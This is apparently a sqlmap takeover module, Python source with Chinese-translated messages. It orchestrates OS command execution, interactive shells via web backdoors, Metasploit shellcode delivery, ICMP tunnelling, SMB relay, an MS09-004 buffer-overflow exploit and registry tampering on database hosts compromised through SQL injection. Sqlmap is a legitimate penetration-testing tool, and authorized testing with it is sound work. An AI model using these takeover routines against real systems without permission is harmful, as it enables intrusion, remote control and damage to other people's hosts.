#!/usr/bin/env python

"""
Copyright (c) 2006-2025 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import os

from lib.core.common import Backend
from lib.core.common import getSafeExString
from lib.core.common import isDigit
from lib.core.common import isStackingAvailable
from lib.core.common import openFile
from lib.core.common import readInput
from lib.core.common import runningAsAdmin
from lib.core.data import conf
from lib.core.data import kb
from lib.core.data import logger
from lib.core.enums import DBMS
from lib.core.enums import OS
from lib.core.exception import SqlmapFilePathException
from lib.core.exception import SqlmapMissingDependence
from lib.core.exception import SqlmapMissingMandatoryOptionException
from lib.core.exception import SqlmapMissingPrivileges
from lib.core.exception import SqlmapNotVulnerableException
from lib.core.exception import SqlmapSystemException
from lib.core.exception import SqlmapUndefinedMethod
from lib.core.exception import SqlmapUnsupportedDBMSException
from lib.takeover.abstraction import Abstraction
from lib.takeover.icmpsh import ICMPsh
from lib.takeover.metasploit import Metasploit
from lib.takeover.registry import Registry

class Takeover(Abstraction, Metasploit, ICMPsh, Registry):
    """
    This class defines generic OS takeover functionalities for plugins.
    """

    def __init__(self):
        self.cmdTblName = ("%soutput" % conf.tablePrefix)
        self.tblField = "data"

        Abstraction.__init__(self)

    def osCmd(self):
        if isStackingAvailable() or conf.direct:
            web = False
        elif not isStackingAvailable() and Backend.isDbms(DBMS.MYSQL):
            infoMsg = "即将使用 Web 后门执行命令"
            logger.info(infoMsg)

            web = True
        else:
            errMsg = "无法执行操作系统命令，通过 "
            errMsg += "后端 DBMS"
            raise SqlmapNotVulnerableException(errMsg)

        self.getRemoteTempPath()
        self.initEnv(web=web)

        if not web or (web and self.webBackdoorUrl is not None):
            self.runCmd(conf.osCmd)

        if not conf.osShell and not conf.osPwn and not conf.cleanup:
            self.cleanup(web=web)

    def osShell(self):
        if isStackingAvailable() or conf.direct:
            web = False
        elif not isStackingAvailable() and Backend.isDbms(DBMS.MYSQL):
            infoMsg = "即将使用 Web 后门提供命令提示符"
            logger.info(infoMsg)

            web = True
        else:
            errMsg = "无法提示交互式操作 "
            errMsg += "通过后端 DBMS 的系统 shell，因为 "
            errMsg += "不支持堆叠查询 SQL 注入"
            raise SqlmapNotVulnerableException(errMsg)

        self.getRemoteTempPath()

        try:
            self.initEnv(web=web)
        except SqlmapFilePathException:
            if not web and not conf.direct:
                infoMsg = "回退到 Web 后门方法..."
                logger.info(infoMsg)

                web = True
                kb.udfFail = True

                self.initEnv(web=web)
            else:
                raise

        if not web or (web and self.webBackdoorUrl is not None):
            self.shell()

        if not conf.osPwn and not conf.cleanup:
            self.cleanup(web=web)

    def osPwn(self):
        goUdf = False
        fallbackToWeb = False
        setupSuccess = False

        self.checkDbmsOs()

        if Backend.isOs(OS.WINDOWS):
            msg = "你想如何建立隧道？"
            msg += "\n[1] TCP: Metasploit Framework（默认）"
            msg += "\n[2] ICMP: icmpsh - ICMP 隧道"

            while True:
                tunnel = readInput(msg, default='1')

                if isDigit(tunnel) and int(tunnel) in (1, 2):
                    tunnel = int(tunnel)
                    break

                else:
                    warnMsg = "无效的值，有效值为 '1' 和 '2'"
                    logger.warning(warnMsg)
        else:
            tunnel = 1

            debugMsg = "隧道只能通过 TCP 建立，当 "
            debugMsg += "后端 DBMS 不是 Windows"
            logger.debug(debugMsg)

        if tunnel == 2:
            isAdmin = runningAsAdmin()

            if not isAdmin:
                errMsg = "你需要以管理员身份运行 sqlmap "
                errMsg += "如果你想建立带外 ICMP "
                errMsg += "隧道，因为 icmpsh 使用原始套接字来 "
                errMsg += "嗅探并构造 ICMP 数据包"
                raise SqlmapMissingPrivileges(errMsg)

            try:
                __import__("impacket")
            except ImportError:
                errMsg = "sqlmap 需要第三方库 'python-impacket' "
                errMsg += "以便运行 icmpsh master。你可以获取于 "
                errMsg += "https://github.com/SecureAuthCorp/impacket"
                raise SqlmapMissingDependence(errMsg)

            filename = "/proc/sys/net/ipv4/icmp_echo_ignore_all"

            if os.path.exists(filename):
                try:
                    with openFile(filename, "wb") as f:
                        f.write("1")
                except IOError as ex:
                    errMsg = "发生了文件打开/写入错误 "
                    errMsg += "针对文件名 '%s' ('%s')" % (filename, getSafeExString(ex))
                    raise SqlmapSystemException(errMsg)
            else:
                errMsg = "你需要禁用你机器的 ICMP 回复 "
                errMsg += "系统范围内。例如在 Linux/Unix 上运行:\n"
                errMsg += "# sysctl -w net.ipv4.icmp_echo_ignore_all=1\n"
                errMsg += "如果你忘了这样做，你将收到 "
                errMsg += "来自数据库服务器的信息，且它 "
                errMsg += "不太可能接收到你发送的命令"
                logger.error(errMsg)

            if Backend.getIdentifiedDbms() in (DBMS.MYSQL, DBMS.PGSQL):
                self.sysUdfs.pop("sys_bineval")

        self.getRemoteTempPath()

        if isStackingAvailable() or conf.direct:
            web = False

            self.initEnv(web=web)

            if tunnel == 1:
                if Backend.getIdentifiedDbms() in (DBMS.MYSQL, DBMS.PGSQL):
                    msg = "你想如何在后端数据库底层操作系统上执行 "
                    msg += "Metasploit shellcode？"
                    msg += "\n[1] 通过 UDF 'sys_bineval'（内存方式，反取证，默认）"
                    msg += "\n[2] 通过 'shellcodeexec'（文件系统方式，64 位系统首选）"

                    while True:
                        choice = readInput(msg, default='1')

                        if isDigit(choice) and int(choice) in (1, 2):
                            choice = int(choice)
                            break

                        else:
                            warnMsg = "无效的值，有效值为 '1' 和 '2'"
                            logger.warning(warnMsg)

                    if choice == 1:
                        goUdf = True

                if goUdf:
                    exitfunc = "thread"
                    setupSuccess = True
                else:
                    exitfunc = "process"

                self.createMsfShellcode(exitfunc=exitfunc, format="raw", extra="BufferRegister=EAX", encode="x86/alpha_mixed")

                if not goUdf:
                    setupSuccess = self.uploadShellcodeexec(web=web)

                    if setupSuccess is not True:
                        if Backend.isDbms(DBMS.MYSQL):
                            fallbackToWeb = True
                        else:
                            msg = "无法挂载操作系统接管"
                            raise SqlmapFilePathException(msg)

                if Backend.isOs(OS.WINDOWS) and Backend.isDbms(DBMS.MYSQL) and conf.privEsc:
                    debugMsg = "默认情况下 Windows 上的 MySQL 以 SYSTEM 身份运行 "
                    debugMsg += "用户，无需提升权限"
                    logger.debug(debugMsg)

            elif tunnel == 2:
                setupSuccess = self.uploadIcmpshSlave(web=web)

                if setupSuccess is not True:
                    if Backend.isDbms(DBMS.MYSQL):
                        fallbackToWeb = True
                    else:
                        msg = "无法挂载操作系统接管"
                        raise SqlmapFilePathException(msg)

        if not setupSuccess and Backend.isDbms(DBMS.MYSQL) and not conf.direct and (not isStackingAvailable() or fallbackToWeb):
            web = True

            if fallbackToWeb:
                infoMsg = "回退到 Web 后门以建立隧道"
            else:
                infoMsg = "即将使用 Web 后门建立隧道"
            logger.info(infoMsg)

            self.initEnv(web=web, forceInit=fallbackToWeb)

            if self.webBackdoorUrl:
                if not Backend.isOs(OS.WINDOWS) and conf.privEsc:
                    # Unset --priv-esc if the back-end DBMS underlying operating
                    # system is not Windows
                    conf.privEsc = False

                    warnMsg = "sqlmap 未实现任何操作系统 "
                    warnMsg += "用户权限提升技术，当 "
                    warnMsg += "后端 DBMS 所在系统不是 Windows"
                    logger.warning(warnMsg)

                if tunnel == 1:
                    self.createMsfShellcode(exitfunc="process", format="raw", extra="BufferRegister=EAX", encode="x86/alpha_mixed")
                    setupSuccess = self.uploadShellcodeexec(web=web)

                    if setupSuccess is not True:
                        msg = "无法挂载操作系统接管"
                        raise SqlmapFilePathException(msg)

                elif tunnel == 2:
                    setupSuccess = self.uploadIcmpshSlave(web=web)

                    if setupSuccess is not True:
                        msg = "无法挂载操作系统接管"
                        raise SqlmapFilePathException(msg)

        if setupSuccess:
            if tunnel == 1:
                self.pwn(goUdf)
            elif tunnel == 2:
                self.icmpPwn()
        else:
            errMsg = "无法提示带外会话"
            raise SqlmapNotVulnerableException(errMsg)

        if not conf.cleanup:
            self.cleanup(web=web)

    def osSmb(self):
        self.checkDbmsOs()

        if not Backend.isOs(OS.WINDOWS):
            errMsg = "后端 DBMS 所在的操作系统是 "
            errMsg += "不是 Windows: 无法执行 SMB "
            errMsg += "中继攻击"
            raise SqlmapUnsupportedDBMSException(errMsg)

        if not isStackingAvailable() and not conf.direct:
            if Backend.getIdentifiedDbms() in (DBMS.PGSQL, DBMS.MSSQL):
                errMsg = "在此后端 DBMS 上只能 "
                errMsg += "执行 SMB 中继攻击，如果堆叠 "
                errMsg += "查询受支持"
                raise SqlmapUnsupportedDBMSException(errMsg)

            elif Backend.isDbms(DBMS.MYSQL):
                debugMsg = "由于不支持堆叠查询，"
                debugMsg += "sqlmap 将执行 SMB 中继 "
                debugMsg += "通过推理盲注 SQL 注入进行攻击"
                logger.debug(debugMsg)

        printWarn = True
        warnMsg = "此攻击不太可能成功 "

        if Backend.isDbms(DBMS.MYSQL):
            warnMsg += "因为默认情况下 Windows 上的 MySQL 以 "
            warnMsg += "Local System 不是真实用户，它 "
            warnMsg += "不发送 NTLM 会话哈希，当连接到 "
            warnMsg += "一个 SMB 服务"

        elif Backend.isDbms(DBMS.PGSQL):
            warnMsg += "因为默认情况下 Windows 上的 PostgreSQL 以 "
            warnMsg += "作为 postgres 用户，它是 "
            warnMsg += "系统，但不在 Administrators 组内"

        elif Backend.isDbms(DBMS.MSSQL) and Backend.isVersionWithin(("2005", "2008")):
            warnMsg += "因为 Microsoft SQL Server %s 常常 " % Backend.getVersion()
            warnMsg += "以 Network Service 身份运行，它不是真实用户，"
            warnMsg += "它不会发送 NTLM 会话哈希，当 "
            warnMsg += "正在连接到 SMB 服务"

        else:
            printWarn = False

        if printWarn:
            logger.warning(warnMsg)

        self.smb()

    def osBof(self):
        if not isStackingAvailable() and not conf.direct:
            return

        if not Backend.isDbms(DBMS.MSSQL) or not Backend.isVersionWithin(("2000", "2005")):
            errMsg = "后端 DBMS 必须是 Microsoft SQL Server "
            errMsg += "2000 或 2005 才能利用基于堆的 "
            errMsg += "'sp_replwritetovarbin' 中的缓冲区溢出 "
            errMsg += "存储过程 (MS09-004)"
            raise SqlmapUnsupportedDBMSException(errMsg)

        infoMsg = "即将利用 Microsoft SQL Server %s " % Backend.getVersion()
        infoMsg += "'sp_replwritetovarbin' 存储过程基于堆的 "
        infoMsg += "缓冲区溢出 (MS09-004)"
        logger.info(infoMsg)

        msg = "此技术可能会使 DBMS 进程拒绝服务，你 "
        msg += "确定要继续利用吗？[y/N] "

        if readInput(msg, default='N', boolean=True):
            self.initEnv(mandatory=False, detailed=True)
            self.getRemoteTempPath()
            self.createMsfShellcode(exitfunc="seh", format="raw", extra="-b 27", encode=True)
            self.bof()

    def uncPathRequest(self):
        errMsg = "必须定义 'uncPathRequest' 方法 "
        errMsg += "到特定 DBMS 插件中"
        raise SqlmapUndefinedMethod(errMsg)

    def _regInit(self):
        if not isStackingAvailable() and not conf.direct:
            return

        self.checkDbmsOs()

        if not Backend.isOs(OS.WINDOWS):
            errMsg = "后端 DBMS 所在的操作系统是 "
            errMsg += "不是 Windows"
            raise SqlmapUnsupportedDBMSException(errMsg)

        self.initEnv()
        self.getRemoteTempPath()

    def regRead(self):
        self._regInit()

        if not conf.regKey:
            default = "HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion"
            msg = "你想读取哪个注册表键？[%s] " % default
            regKey = readInput(msg, default=default)
        else:
            regKey = conf.regKey

        if not conf.regVal:
            default = "ProductName"
            msg = "你想读取哪个注册表键值？[%s] " % default
            regVal = readInput(msg, default=default)
        else:
            regVal = conf.regVal

        infoMsg = "正在读取 Windows 注册表路径 '%s\\%s' " % (regKey, regVal)
        logger.info(infoMsg)

        return self.readRegKey(regKey, regVal, True)

    def regAdd(self):
        self._regInit()

        errMsg = "缺少必需的选项"

        if not conf.regKey:
            msg = "你想写入哪个注册表键？ "
            regKey = readInput(msg)

            if not regKey:
                raise SqlmapMissingMandatoryOptionException(errMsg)
        else:
            regKey = conf.regKey

        if not conf.regVal:
            msg = "你想写入哪个注册表键值？ "
            regVal = readInput(msg)

            if not regVal:
                raise SqlmapMissingMandatoryOptionException(errMsg)
        else:
            regVal = conf.regVal

        if not conf.regData:
            msg = "你想写入什么注册表键值数据？ "
            regData = readInput(msg)

            if not regData:
                raise SqlmapMissingMandatoryOptionException(errMsg)
        else:
            regData = conf.regData

        if not conf.regType:
            default = "REG_SZ"
            msg = "它是什么注册表键值数据类型？ "
            msg += "[%s] " % default
            regType = readInput(msg, default=default)
        else:
            regType = conf.regType

        infoMsg = "正在添加 Windows 注册表路径 '%s\\%s' " % (regKey, regVal)
        infoMsg += "使用数据 '%s'。 " % regData
        infoMsg += "仅当运行数据库的用户 "
        infoMsg += "进程拥有修改 Windows 注册表的权限。"
        logger.info(infoMsg)

        self.addRegKey(regKey, regVal, regType, regData)

    def regDel(self):
        self._regInit()

        errMsg = "缺少必需的选项"

        if not conf.regKey:
            msg = "你想删除哪个注册表键？ "
            regKey = readInput(msg)

            if not regKey:
                raise SqlmapMissingMandatoryOptionException(errMsg)
        else:
            regKey = conf.regKey

        if not conf.regVal:
            msg = "你想删除哪个注册表键值？ "
            regVal = readInput(msg)

            if not regVal:
                raise SqlmapMissingMandatoryOptionException(errMsg)
        else:
            regVal = conf.regVal

        message = "你确定要删除 Windows "
        message += "注册表路径 '%s\\%s 吗？[y/N] " % (regKey, regVal)

        if not readInput(message, default='N', boolean=True):
            return

        infoMsg = "正在删除 Windows 注册表路径 '%s\\%s'。 " % (regKey, regVal)
        infoMsg += "仅当运行数据库的用户 "
        infoMsg += "进程拥有修改 Windows 注册表的权限。"
        logger.info(infoMsg)

        self.delRegKey(regKey, regVal)
